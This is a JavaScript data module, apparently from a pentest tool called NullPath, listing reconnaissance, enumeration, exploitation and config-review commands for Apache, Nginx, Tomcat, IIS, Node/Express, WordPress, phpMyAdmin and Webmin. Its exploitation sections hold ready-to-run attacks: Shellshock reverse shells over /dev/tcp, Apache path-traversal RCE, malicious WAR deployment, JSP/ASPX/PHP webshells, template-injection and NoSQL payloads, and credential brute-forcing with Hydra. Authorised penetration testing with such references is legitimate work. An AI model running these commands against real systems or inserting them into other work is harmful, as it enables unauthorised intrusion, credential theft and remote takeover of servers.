// ============================================================
// NullPath Command Library — Web Technologies
// Source-backed commands from HackTricks, OWASP WSTG, tool docs
// ============================================================

export const webCommands = {
  'apache-httpd': {
    reconnaissance: [
      { name: 'Nmap HTTP scan', cmd: 'nmap -sV -sC -p 80,443,8080 {{target}}', desc: 'Service detection + default scripts on common HTTP ports', source: 'nmap-docs' },
      { name: 'Nmap all HTTP scripts', cmd: 'nmap --script http-* -p {{port}} {{target}}', desc: 'Run all HTTP NSE scripts for comprehensive enumeration', source: 'nmap-docs' },
      { name: 'WhatWeb fingerprint', cmd: 'whatweb -a 3 http://{{target}}:{{port}}', desc: 'Aggressive web technology fingerprinting — identifies Apache version, modules, OS', source: 'hacktricks' },
      { name: 'Wappalyzer CLI', cmd: 'wappalyzer http://{{target}}', desc: 'Technology stack identification', source: 'tool-docs' },
      { name: 'curl headers', cmd: 'curl -I http://{{target}}', desc: 'Grab response headers — Server, X-Powered-By, etc.', source: 'hacktricks' },
      { name: 'curl verbose TLS', cmd: 'curl -vvv https://{{target}} 2>&1 | grep -i "server\\|x-powered"', desc: 'Extract server identification from verbose curl output', source: 'hacktricks' },
    ],
    enumeration: [
      { name: 'Gobuster dir scan', cmd: 'gobuster dir -u http://{{target}} -w /usr/share/wordlists/dirb/common.txt -t 50 -o gobuster.txt', desc: 'Directory brute-force with common wordlist', source: 'hacktricks' },
      { name: 'Gobuster with extensions', cmd: 'gobuster dir -u http://{{target}} -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt,bak,old,conf -t 50', desc: 'Directory + file extension brute-force', source: 'hacktricks' },
      { name: 'Feroxbuster recursive', cmd: 'feroxbuster -u http://{{target}} -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt --depth 3 -t 100', desc: 'Recursive directory brute-force — faster than gobuster', source: 'tool-docs' },
      { name: 'ffuf directory fuzzing', cmd: 'ffuf -u http://{{target}}/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,301,302,403 -o ffuf.json', desc: 'Fast web fuzzer for content discovery', source: 'tool-docs' },
      { name: 'ffuf vhost discovery', cmd: 'ffuf -u http://{{target}} -H "Host: FUZZ.{{domain}}" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -mc 200 -fs {{size}}', desc: 'Virtual host discovery via Host header fuzzing', source: 'hacktricks' },
      { name: 'Nikto scan', cmd: 'nikto -h http://{{target}} -o nikto.txt', desc: 'Comprehensive web vulnerability scanner — checks for server misconfig, default files, dangerous CGIs', source: 'owasp-wstg' },
      { name: 'server-status check', cmd: 'curl http://{{target}}/server-status', desc: 'Check Apache mod_status — reveals active connections, request details, VHosts', source: 'hacktricks' },
      { name: 'server-info check', cmd: 'curl http://{{target}}/server-info', desc: 'Check Apache mod_info — reveals loaded modules, configuration', source: 'hacktricks' },
      { name: 'Apache .htaccess bypass 1', cmd: 'curl http://{{target}}/{{path}}/.htaccess', desc: 'Attempt to download .htaccess file', source: 'hacktricks' },
      { name: 'Apache .htpasswd discovery', cmd: 'curl http://{{target}}/{{path}}/.htpasswd', desc: 'Attempt to download .htpasswd password file', source: 'hacktricks' },
      { name: 'CGI enumeration', cmd: 'gobuster dir -u http://{{target}}/cgi-bin/ -w /usr/share/seclists/Discovery/Web-Content/CGIs.txt -x sh,pl,cgi', desc: 'CGI script enumeration for Shellshock testing', source: 'hacktricks' },
      { name: 'Wafw00f WAF detection', cmd: 'wafw00f http://{{target}}', desc: 'Detect Web Application Firewall', source: 'tool-docs' },
    ],
    exploitation: [
      { name: 'Shellshock test', cmd: "curl -H 'User-Agent: () { :; }; echo; /bin/cat /etc/passwd' http://{{target}}/cgi-bin/{{script}}", desc: 'CVE-2014-6271 Shellshock — RCE via CGI scripts with bash', source: 'hacktricks', cve: 'CVE-2014-6271' },
      { name: 'Shellshock reverse shell', cmd: "curl -H 'User-Agent: () { :; }; /bin/bash -i >& /dev/tcp/{{lhost}}/{{lport}} 0>&1' http://{{target}}/cgi-bin/{{script}}", desc: 'Shellshock RCE with reverse shell', source: 'hacktricks', cve: 'CVE-2014-6271' },
      { name: 'mod_cgi RCE via .htaccess', cmd: "echo 'Options +ExecCGI\\nAddHandler cgi-script .sh' > .htaccess", desc: 'If .htaccess upload is possible and mod_cgi is enabled, enable CGI execution', source: 'hacktricks' },
      { name: 'Path traversal CVE-2021-41773', cmd: 'curl --path-as-is "http://{{target}}/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"', desc: 'Apache 2.4.49 path traversal', source: 'hacktricks', cve: 'CVE-2021-41773' },
      { name: 'RCE CVE-2021-42013', cmd: 'curl --path-as-is "http://{{target}}/cgi-bin/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/bin/sh" -d "echo;id"', desc: 'Apache 2.4.50 RCE — bypass for CVE-2021-41773 fix', source: 'hacktricks', cve: 'CVE-2021-42013' },
      { name: 'mod_proxy SSRF', cmd: 'curl "http://{{target}}/proxy/http://127.0.0.1:{{internal_port}}"', desc: 'SSRF via misconfigured mod_proxy', source: 'hacktricks' },
      { name: 'Nmap Shellshock check', cmd: 'nmap --script http-shellshock --script-args uri=/cgi-bin/{{script}} -p {{port}} {{target}}', desc: 'Automated Shellshock detection', source: 'nmap-docs' },
    ],
    configReview: [
      { name: 'Check httpd.conf', cmd: 'cat /etc/apache2/apache2.conf /etc/httpd/conf/httpd.conf 2>/dev/null', desc: 'Main Apache configuration', source: 'cis-benchmarks' },
      { name: 'List enabled modules', cmd: 'apache2ctl -M 2>/dev/null || httpd -M 2>/dev/null', desc: 'List all loaded Apache modules', source: 'cis-benchmarks' },
      { name: 'Check SSL config', cmd: 'cat /etc/apache2/mods-enabled/ssl.conf 2>/dev/null', desc: 'Review SSL/TLS configuration', source: 'cis-benchmarks' },
      { name: 'Find all .htaccess', cmd: 'find /var/www -name ".htaccess" -exec cat {} \\;', desc: 'Find and display all .htaccess files', source: 'cis-benchmarks' },
      { name: 'Check ServerTokens', cmd: 'grep -ri "ServerTokens\\|ServerSignature" /etc/apache2/ /etc/httpd/', desc: 'Check information disclosure settings', source: 'cis-benchmarks' },
    ],
  },

  'nginx': {
    reconnaissance: [
      { name: 'Nmap Nginx scan', cmd: 'nmap -sV -sC -p 80,443,8080 {{target}}', desc: 'Service detection on common HTTP ports', source: 'nmap-docs' },
      { name: 'curl headers', cmd: 'curl -I http://{{target}} 2>&1 | grep -i server', desc: 'Grab server header — identifies Nginx version', source: 'hacktricks' },
      { name: 'WhatWeb scan', cmd: 'whatweb -a 3 http://{{target}}', desc: 'Aggressive fingerprinting', source: 'tool-docs' },
    ],
    enumeration: [
      { name: 'stub_status check', cmd: 'curl http://{{target}}/nginx_status', desc: 'Check Nginx stub_status — connection counts, request rates', source: 'hacktricks' },
      { name: 'stub_status alt paths', cmd: 'for path in /nginx_status /server-status /status /basic_status; do echo "=== $path ===" && curl -s http://{{target}}$path; done', desc: 'Check common stub_status paths', source: 'hacktricks' },
      { name: 'Gobuster dir scan', cmd: 'gobuster dir -u http://{{target}} -w /usr/share/seclists/Discovery/Web-Content/common.txt -t 50', desc: 'Content discovery', source: 'hacktricks' },
      { name: 'Feroxbuster recursive', cmd: 'feroxbuster -u http://{{target}} -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt --depth 3', desc: 'Recursive brute-force', source: 'tool-docs' },
    ],
    exploitation: [
      { name: 'Off-by-slash test', cmd: 'curl http://{{target}}/{{location}}../{{sensitive_file}}', desc: 'Nginx off-by-slash — if location /files { alias /data/files/ } then /files../etc/passwd reads outside', source: 'hacktricks' },
      { name: 'Alias traversal test', cmd: 'curl http://{{target}}/{{alias_path}}../../../etc/passwd', desc: 'Path traversal via misconfigured alias directive', source: 'hacktricks' },
      { name: 'CRLF injection', cmd: 'curl "http://{{target}}/%0d%0aX-Injected: header"', desc: 'CRLF injection in Nginx — header injection', source: 'hacktricks' },
      { name: 'Request smuggling', cmd: 'printf "GET / HTTP/1.1\\r\\nHost: {{target}}\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n0\\r\\n\\r\\nGET /admin HTTP/1.1\\r\\nHost: {{target}}\\r\\n\\r\\n" | nc {{target}} 80', desc: 'HTTP request smuggling attempt', source: 'portswigger-docs' },
      { name: 'Raw backend exposure', cmd: 'curl -H "Host: localhost" http://{{target}}', desc: 'Access internal backend by bypassing vhost routing', source: 'hacktricks' },
    ],
    configReview: [
      { name: 'Main config', cmd: 'cat /etc/nginx/nginx.conf', desc: 'Review main Nginx configuration', source: 'cis-benchmarks' },
      { name: 'Site configs', cmd: 'cat /etc/nginx/sites-enabled/*', desc: 'Review all enabled site configurations', source: 'cis-benchmarks' },
      { name: 'Find misconfigs', cmd: 'nginx -T 2>/dev/null | grep -E "alias|proxy_pass|location" | head -50', desc: 'Dump full config and check alias/proxy directives', source: 'hacktricks' },
      { name: 'Check proxy headers', cmd: 'grep -ri "proxy_set_header\\|proxy_pass" /etc/nginx/', desc: 'Check reverse proxy header forwarding', source: 'hacktricks' },
    ],
  },

  'tomcat': {
    reconnaissance: [
      { name: 'Nmap Tomcat scan', cmd: 'nmap -sV -sC -p 8080,8443,8009 {{target}}', desc: 'Detect Tomcat on common ports including AJP', source: 'nmap-docs' },
      { name: 'curl version check', cmd: 'curl -s http://{{target}}:8080/ | grep -i "apache tomcat"', desc: 'Check default page for version disclosure', source: 'hacktricks' },
      { name: 'Nmap HTTP enum', cmd: 'nmap --script http-enum -p 8080 {{target}}', desc: 'Enumerate common Tomcat paths', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'Manager app check', cmd: 'curl -s http://{{target}}:8080/manager/html', desc: 'Check if Tomcat Manager is accessible', source: 'hacktricks' },
      { name: 'Host Manager check', cmd: 'curl -s http://{{target}}:8080/host-manager/html', desc: 'Check if Host Manager is accessible', source: 'hacktricks' },
      { name: 'Manager status', cmd: 'curl -s http://{{target}}:8080/manager/status', desc: 'Check status page — may leak version', source: 'hacktricks' },
      { name: 'Example apps', cmd: 'curl -s http://{{target}}:8080/examples/', desc: 'Check for example applications (JSP, Servlet, WebSocket)', source: 'owasp-wstg' },
      { name: 'Gobuster Tomcat', cmd: 'gobuster dir -u http://{{target}}:8080 -w /usr/share/seclists/Discovery/Web-Content/tomcat.txt -t 50', desc: 'Tomcat-specific content discovery', source: 'hacktricks' },
      { name: 'AJP port check', cmd: 'nmap -sV -p 8009 {{target}}', desc: 'Check if AJP connector is exposed', source: 'hacktricks' },
      { name: 'Version from 404', cmd: 'curl -s http://{{target}}:8080/nonexistent_page_12345 | grep -i "apache tomcat"', desc: 'Version disclosure via 404 error page', source: 'hacktricks' },
    ],
    exploitation: [
      { name: 'Default credentials test', cmd: 'curl -u tomcat:tomcat http://{{target}}:8080/manager/html', desc: 'Test default Tomcat Manager credentials', source: 'hacktricks' },
      { name: 'Common cred pairs', cmd: 'for cred in tomcat:tomcat admin:admin manager:manager role1:role1 tomcat:s3cret admin:password; do echo "Testing $cred" && curl -s -o /dev/null -w "%{http_code}" -u $cred http://{{target}}:8080/manager/html; echo; done', desc: 'Brute-force common Tomcat credentials', source: 'hacktricks' },
      { name: 'Hydra Tomcat Manager', cmd: 'hydra -L /usr/share/seclists/Usernames/top-usernames-shortlist.txt -P /usr/share/seclists/Passwords/Default-Credentials/tomcat-betterdefaultpasslist.txt {{target}} -s 8080 http-get /manager/html', desc: 'Credential brute-force via Hydra', source: 'hacktricks' },
      { name: 'WAR deploy — msfvenom', cmd: 'msfvenom -p java/jsp_shell_reverse_tcp LHOST={{lhost}} LPORT={{lport}} -f war -o shell.war', desc: 'Generate malicious WAR file with reverse shell', source: 'hacktricks' },
      { name: 'WAR deploy — upload', cmd: 'curl -u {{user}}:{{pass}} --upload-file shell.war "http://{{target}}:8080/manager/text/deploy?path=/shell"', desc: 'Deploy WAR file via Manager text interface', source: 'hacktricks' },
      { name: 'WAR trigger', cmd: 'curl http://{{target}}:8080/shell/', desc: 'Trigger the deployed web shell', source: 'hacktricks' },
      { name: 'WAR undeploy', cmd: 'curl -u {{user}}:{{pass}} "http://{{target}}:8080/manager/text/undeploy?path=/shell"', desc: 'Remove deployed WAR (cleanup)', source: 'hacktricks' },
      { name: 'Ghostcat (CVE-2020-1938)', cmd: 'python3 ajpShooter.py http://{{target}} 8009 /WEB-INF/web.xml read', desc: 'AJP Ghostcat — read files from Tomcat via AJP connector', source: 'hacktricks', cve: 'CVE-2020-1938' },
      { name: 'Ghostcat via Nmap', cmd: 'nmap --script ajp-request -p 8009 {{target}}', desc: 'Nmap AJP request script', source: 'nmap-docs' },
      { name: 'JSP webshell upload', cmd: 'echo \'<%Runtime.getRuntime().exec(request.getParameter("cmd"));%>\' > cmd.jsp && zip -r cmd.war cmd.jsp', desc: 'Create minimal JSP webshell WAR', source: 'hacktricks' },
      { name: 'JSP full webshell', cmd: "echo '<%@ page import=\"java.io.*\" %><%Process p=Runtime.getRuntime().exec(request.getParameter(\"cmd\"));BufferedReader br=new BufferedReader(new InputStreamReader(p.getInputStream()));String l;while((l=br.readLine())!=null){out.println(l);}%>' > cmd.jsp", desc: 'JSP webshell with output', source: 'hacktricks' },
    ],
    configReview: [
      { name: 'tomcat-users.xml', cmd: 'cat /opt/tomcat/conf/tomcat-users.xml /etc/tomcat*/tomcat-users.xml 2>/dev/null', desc: 'Read Tomcat user credentials file', source: 'hacktricks' },
      { name: 'server.xml', cmd: 'cat /opt/tomcat/conf/server.xml', desc: 'Main Tomcat configuration — connectors, ports, SSL', source: 'cis-benchmarks' },
      { name: 'web.xml', cmd: 'cat /opt/tomcat/conf/web.xml', desc: 'Global web application configuration', source: 'cis-benchmarks' },
      { name: 'context.xml', cmd: 'cat /opt/tomcat/conf/context.xml', desc: 'Context configuration — database connections', source: 'cis-benchmarks' },
      { name: 'Manager context', cmd: 'cat /opt/tomcat/webapps/manager/META-INF/context.xml', desc: 'Manager app access restrictions (RemoteAddrValve)', source: 'hacktricks' },
    ],
  },

  'iis': {
    reconnaissance: [
      { name: 'Nmap IIS scan', cmd: 'nmap -sV -sC -p 80,443 {{target}}', desc: 'Service detection — identifies IIS version', source: 'nmap-docs' },
      { name: 'Nmap IIS scripts', cmd: 'nmap --script http-iis-* -p 80,443 {{target}}', desc: 'All IIS-specific NSE scripts', source: 'nmap-docs' },
      { name: 'curl headers', cmd: 'curl -I http://{{target}} | grep -i "server\\|x-aspnet\\|x-powered"', desc: 'IIS + ASP.NET header identification', source: 'hacktricks' },
    ],
    enumeration: [
      { name: 'IIS shortname scan', cmd: 'java -jar iis_shortname_scanner.jar http://{{target}}/', desc: 'Enumerate 8.3 short filenames via tilde (~) character', source: 'hacktricks' },
      { name: 'IIS shortname via Nmap', cmd: 'nmap --script http-iis-short-name-brute -p 80 {{target}}', desc: 'Nmap IIS short filename brute-force', source: 'nmap-docs' },
      { name: 'trace.axd check', cmd: 'curl http://{{target}}/trace.axd', desc: 'Check ASP.NET trace handler', source: 'hacktricks' },
      { name: 'elmah.axd check', cmd: 'curl http://{{target}}/elmah.axd', desc: 'Check ELMAH error log handler', source: 'hacktricks' },
      { name: 'WebDAV detection', cmd: 'curl -X OPTIONS http://{{target}}/ -I | grep -i "dav\\|allow"', desc: 'Check for WebDAV support', source: 'hacktricks' },
      { name: 'davtest', cmd: 'davtest -url http://{{target}}', desc: 'Test WebDAV upload capabilities', source: 'hacktricks' },
      { name: 'web.config download', cmd: 'curl http://{{target}}/web.config', desc: 'Attempt to download web.config', source: 'hacktricks' },
      { name: 'Gobuster IIS', cmd: 'gobuster dir -u http://{{target}} -w /usr/share/seclists/Discovery/Web-Content/IIS.fuzz.txt -t 50', desc: 'IIS-specific content discovery', source: 'hacktricks' },
      { name: 'NTLM info leak', cmd: 'curl -sI http://{{target}} --ntlm -u : | grep -i "www-authenticate"', desc: 'Extract internal hostname from NTLM challenge', source: 'hacktricks' },
      { name: 'NTLM info decode', cmd: 'python3 -c "import base64; print(base64.b64decode(\'{{ntlm_challenge}}\'))"', desc: 'Decode NTLM type 2 message for hostname/domain', source: 'hacktricks' },
    ],
    exploitation: [
      { name: 'ViewState deserialization', cmd: 'ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "cmd /c {{command}}" --validationalg="SHA1" --validationkey="{{key}}"', desc: 'ViewState deserialization RCE if machine key is known', source: 'hacktricks' },
      { name: 'WebDAV upload shell', cmd: 'cadaver http://{{target}}\nput shell.aspx', desc: 'Upload ASPX webshell via WebDAV', source: 'hacktricks' },
      { name: 'IIS RCE CVE-2017-7269', cmd: "python2 iis6_exploit.py {{target}} 80 {{lhost}} {{lport}}", desc: 'IIS 6.0 WebDAV buffer overflow RCE', source: 'exploit-db', cve: 'CVE-2017-7269' },
      { name: 'HTTP.sys RCE (CVE-2015-1635)', cmd: 'curl -v http://{{target}} -H "Range: bytes=0-18446744073709551615"', desc: 'MS15-034 HTTP.sys integer overflow — may BSOD', source: 'hacktricks', cve: 'CVE-2015-1635' },
      { name: 'ASPX webshell', cmd: '<%@ Page Language="C#" %><% System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo("cmd","/c " + Request["cmd"]){UseShellExecute=false,RedirectStandardOutput=true}); %>', desc: 'Minimal ASPX command webshell', source: 'hacktricks' },
    ],
    configReview: [
      { name: 'web.config', cmd: 'type C:\\inetpub\\wwwroot\\web.config', desc: 'Read web.config for connection strings and keys', source: 'hacktricks' },
      { name: 'applicationHost.config', cmd: 'type C:\\Windows\\System32\\inetsrv\\config\\applicationHost.config', desc: 'IIS master configuration — all sites, bindings, auth', source: 'cis-benchmarks' },
      { name: 'Machine key extraction', cmd: 'type C:\\inetpub\\wwwroot\\web.config | findstr /i "machineKey"', desc: 'Extract machine key for ViewState attacks', source: 'hacktricks' },
      { name: 'IIS logs', cmd: 'dir C:\\inetpub\\logs\\LogFiles\\', desc: 'Check IIS log file locations', source: 'hacktricks' },
    ],
  },

  'nodejs-express': {
    reconnaissance: [
      { name: 'Nmap Node.js detection', cmd: 'nmap -sV -p 3000,5000,8080,8443,9229 {{target}}', desc: 'Detect Node.js on common dev ports', source: 'nmap-docs' },
      { name: 'Debug port check', cmd: 'nmap -sV -p 9229 {{target}}', desc: 'Check V8 inspector debug port', source: 'hacktricks' },
      { name: 'curl headers', cmd: 'curl -I http://{{target}}:{{port}} | grep -i "x-powered-by\\|express"', desc: 'X-Powered-By: Express header', source: 'hacktricks' },
    ],
    enumeration: [
      { name: 'Source map discovery', cmd: 'curl -s http://{{target}}/main.js.map', desc: 'Check for exposed source maps', source: 'hacktricks' },
      { name: 'node_modules exposed', cmd: 'curl -s http://{{target}}/node_modules/express/package.json', desc: 'Check if node_modules is served', source: 'hacktricks' },
      { name: 'package.json exposed', cmd: 'curl -s http://{{target}}/package.json', desc: 'Check if package.json is accessible', source: 'hacktricks' },
      { name: '.env file check', cmd: 'curl -s http://{{target}}/.env', desc: 'Check for exposed environment variables', source: 'hacktricks' },
      { name: 'Common API paths', cmd: 'gobuster dir -u http://{{target}} -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt -t 50', desc: 'API endpoint discovery', source: 'hacktricks' },
      { name: 'Express error trigger', cmd: "curl -s 'http://{{target}}/{{path}}?__proto__[test]=1'", desc: 'Trigger error to reveal stack trace with file paths', source: 'hacktricks' },
    ],
    exploitation: [
      { name: 'Debug port RCE', cmd: 'node -e "const ws=require(\'ws\');const c=new ws(\'ws://{{target}}:9229\');c.on(\'open\',()=>c.send(JSON.stringify({id:1,method:\'Runtime.evaluate\',params:{expression:\'require(\\\"child_process\\\").execSync(\\\"id\\\").toString()\'}})))"', desc: 'RCE via exposed Node.js debug port (V8 inspector)', source: 'hacktricks' },
      { name: 'Prototype pollution test', cmd: "curl -X POST http://{{target}}/api/merge -H 'Content-Type: application/json' -d '{\"__proto__\":{\"admin\":true}}'", desc: 'Prototype pollution via JSON body', source: 'hacktricks' },
      { name: 'Prototype pollution query', cmd: "curl 'http://{{target}}/api?__proto__[admin]=1'", desc: 'Prototype pollution via query parameter', source: 'hacktricks' },
      { name: 'SSRF via URL parsing', cmd: "curl 'http://{{target}}/fetch?url=http://127.0.0.1:{{internal_port}}'", desc: 'SSRF via URL parameter', source: 'hacktricks' },
      { name: 'Template injection (EJS)', cmd: "curl 'http://{{target}}/?name=<%25=%20process.mainModule.require(\"child_process\").execSync(\"id\")%20%25>'", desc: 'Server-side template injection in EJS', source: 'hacktricks' },
      { name: 'Template injection (Pug)', cmd: "curl -d \"name=#{function(){localLoad=global.process.mainModule.constructor._load;sh=localLoad('child_process').execSync('id')}()}\" http://{{target}}/", desc: 'SSTI in Pug/Jade templates', source: 'payloadsallthethings' },
      { name: 'NoSQL injection', cmd: "curl -X POST http://{{target}}/login -H 'Content-Type: application/json' -d '{\"username\":{\"$ne\":\"\"},\"password\":{\"$ne\":\"\"}}'", desc: 'MongoDB operator injection for auth bypass', source: 'hacktricks' },
    ],
    configReview: [
      { name: 'Process list', cmd: 'ps aux | grep node', desc: 'Check Node.js processes and arguments', source: 'hacktricks' },
      { name: 'Environment vars', cmd: 'cat /proc/$(pgrep -f node)/environ | tr \'\\0\' \'\\n\'', desc: 'Read Node.js process environment variables', source: 'hacktricks' },
      { name: 'PM2 config', cmd: 'cat ecosystem.config.js pm2.json 2>/dev/null', desc: 'PM2 process manager config', source: 'hacktricks' },
    ],
  },

  'wordpress': {
    reconnaissance: [
      { name: 'WPScan enumerate all', cmd: 'wpscan --url http://{{target}} -e ap,at,u --api-token {{api_token}}', desc: 'Enumerate all plugins (ap), all themes (at), users (u)', source: 'hacktricks' },
      { name: 'WPScan aggressive', cmd: 'wpscan --url http://{{target}} -e vp,vt,u --plugins-detection aggressive --api-token {{api_token}}', desc: 'Aggressive plugin/theme detection + vulnerability lookup', source: 'hacktricks' },
      { name: 'curl WP version', cmd: 'curl -s http://{{target}}/ | grep -i "wp-content\\|wordpress\\|wp-includes"', desc: 'Confirm WordPress from page source', source: 'hacktricks' },
      { name: 'Version from meta', cmd: 'curl -s http://{{target}}/ | grep \'name="generator"\'', desc: 'WordPress version from meta generator tag', source: 'hacktricks' },
    ],
    enumeration: [
      { name: 'User enumeration — API', cmd: 'curl -s http://{{target}}/wp-json/wp/v2/users | jq .[].slug', desc: 'User enumeration via REST API', source: 'hacktricks' },
      { name: 'User enumeration — author', cmd: 'for i in $(seq 1 20); do curl -s -o /dev/null -w "%{http_code} %{redirect_url}\\n" http://{{target}}/?author=$i; done', desc: 'User enumeration via author ID bruteforce', source: 'hacktricks' },
      { name: 'Plugin enumeration', cmd: 'curl -s http://{{target}}/wp-content/plugins/ 2>/dev/null', desc: 'Directory listing of plugins folder', source: 'hacktricks' },
      { name: 'xmlrpc.php check', cmd: "curl -s -X POST http://{{target}}/xmlrpc.php -d '<methodCall><methodName>system.listMethods</methodName></methodCall>'", desc: 'XML-RPC method listing', source: 'hacktricks' },
      { name: 'xmlrpc multicall', cmd: "curl -s -X POST http://{{target}}/xmlrpc.php -d '<methodCall><methodName>system.multicall</methodName><params><param><value><array><data><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>{{password}}</string></value></data></array></value></member></struct></value></data></array></value></param></params></methodCall>'", desc: 'Brute-force via XML-RPC multicall — test many passwords per request', source: 'hacktricks' },
      { name: 'wp-config.php backup', cmd: 'curl -s http://{{target}}/wp-config.php.bak http://{{target}}/wp-config.php.old http://{{target}}/wp-config.php.save http://{{target}}/wp-config.php~ http://{{target}}/wp-config.php.swp', desc: 'Check for backup copies of wp-config.php', source: 'hacktricks' },
      { name: 'debug.log check', cmd: 'curl -s http://{{target}}/wp-content/debug.log', desc: 'Check for exposed WordPress debug log', source: 'hacktricks' },
      { name: 'uploads directory', cmd: 'curl -s http://{{target}}/wp-content/uploads/', desc: 'Check uploads directory listing', source: 'hacktricks' },
      { name: 'Readme disclosure', cmd: 'curl -s http://{{target}}/readme.html', desc: 'WordPress readme — may show version', source: 'hacktricks' },
    ],
    exploitation: [
      { name: 'WPScan brute-force', cmd: 'wpscan --url http://{{target}} -U admin -P /usr/share/wordlists/rockyou.txt --max-threads 50', desc: 'Brute-force WordPress login', source: 'hacktricks' },
      { name: 'Hydra WP login', cmd: 'hydra -l admin -P /usr/share/wordlists/rockyou.txt {{target}} http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:F=Invalid"', desc: 'WordPress brute-force via Hydra', source: 'hacktricks' },
      { name: 'Theme editor RCE', cmd: '# Via wp-admin → Appearance → Theme Editor → 404.php\n# Add: <?php system($_GET["cmd"]); ?>\n# Access: http://{{target}}/wp-content/themes/{{theme}}/404.php?cmd=id', desc: 'RCE via Theme Editor (requires admin access)', source: 'hacktricks' },
      { name: 'Plugin upload RCE', cmd: '# Create malicious plugin:\n# <?php /* Plugin Name: Shell */ system($_GET["cmd"]); ?>\n# Zip and upload via wp-admin → Plugins → Add New → Upload', desc: 'RCE via malicious plugin upload', source: 'hacktricks' },
      { name: 'MSF wp_admin_shell_upload', cmd: 'msfconsole -x "use exploit/unix/webapp/wp_admin_shell_upload; set RHOSTS {{target}}; set USERNAME admin; set PASSWORD {{password}}; set LHOST {{lhost}}; run"', desc: 'Metasploit module for WP admin RCE', source: 'hacktricks' },
    ],
    configReview: [
      { name: 'wp-config.php', cmd: 'cat /var/www/html/wp-config.php', desc: 'WordPress config — DB credentials, salts, debug mode', source: 'hacktricks' },
      { name: 'DB credentials', cmd: "grep -i 'DB_\\|debug\\|salt' /var/www/html/wp-config.php", desc: 'Extract database credentials and debug settings', source: 'hacktricks' },
    ],
  },

  'phpmyadmin': {
    reconnaissance: [
      { name: 'Detect phpMyAdmin', cmd: 'gobuster dir -u http://{{target}} -w /usr/share/seclists/Discovery/Web-Content/CommonBackups.txt -t 50', desc: 'Discover phpMyAdmin paths', source: 'hacktricks' },
      { name: 'Common paths', cmd: 'for p in /phpmyadmin /pma /myadmin /phpMyAdmin /dbadmin; do echo "$p:$(curl -s -o /dev/null -w %{http_code} http://{{target}}$p)"; done', desc: 'Check common phpMyAdmin locations', source: 'hacktricks' },
    ],
    exploitation: [
      { name: 'Default credentials', cmd: 'curl -c cookies.txt -d "pma_username=root&pma_password=&server=1" http://{{target}}/phpmyadmin/index.php', desc: 'Test blank root password', source: 'hacktricks' },
      { name: 'SQL to shell', cmd: 'SELECT "<?php system($_GET[\'cmd\']); ?>" INTO OUTFILE "/var/www/html/shell.php"', desc: 'Write PHP webshell via SQL query (requires FILE priv)', source: 'hacktricks' },
      { name: 'Setup.php RCE', cmd: 'curl http://{{target}}/phpmyadmin/setup/', desc: 'Check for exposed setup script', source: 'hacktricks' },
      { name: 'CVE-2018-12613 LFI', cmd: 'curl "http://{{target}}/phpmyadmin/index.php?target=db_sql.php%253f/../../../../etc/passwd"', desc: 'phpMyAdmin 4.8.x LFI', source: 'hacktricks', cve: 'CVE-2018-12613' },
    ],
  },

  'webmin': {
    reconnaissance: [
      { name: 'Nmap Webmin', cmd: 'nmap -sV -p 10000 {{target}}', desc: 'Detect Webmin on default port', source: 'nmap-docs' },
      { name: 'curl Webmin', cmd: 'curl -k https://{{target}}:10000', desc: 'Check Webmin web interface (usually HTTPS)', source: 'hacktricks' },
    ],
    exploitation: [
      { name: 'Default credentials', cmd: 'curl -k -d "user=admin&pass=admin" https://{{target}}:10000/session_login.cgi', desc: 'Test default Webmin credentials', source: 'hacktricks' },
      { name: 'CVE-2019-15107 RCE', cmd: 'curl -k "https://{{target}}:10000/password_change.cgi" -d "user=root&pam=&expired=2&old=id%7Cid&new1=test&new2=test"', desc: 'Webmin 1.890 unauthenticated RCE via password change', source: 'hacktricks', cve: 'CVE-2019-15107' },
      { name: 'CVE-2019-15107 MSF', cmd: 'msfconsole -x "use exploit/linux/http/webmin_backdoor; set RHOSTS {{target}}; set SSL true; set LHOST {{lhost}}; run"', desc: 'Metasploit Webmin backdoor exploit', source: 'exploit-db', cve: 'CVE-2019-15107' },
      { name: 'CVE-2012-2982 RCE', cmd: 'curl -k --cookie "sid={{session}}" "https://{{target}}:10000/file/show.cgi/bin/{{lhost}}|{{command}}|"', desc: 'Webmin file manager RCE', source: 'exploit-db', cve: 'CVE-2012-2982' },
    ],
  },
};
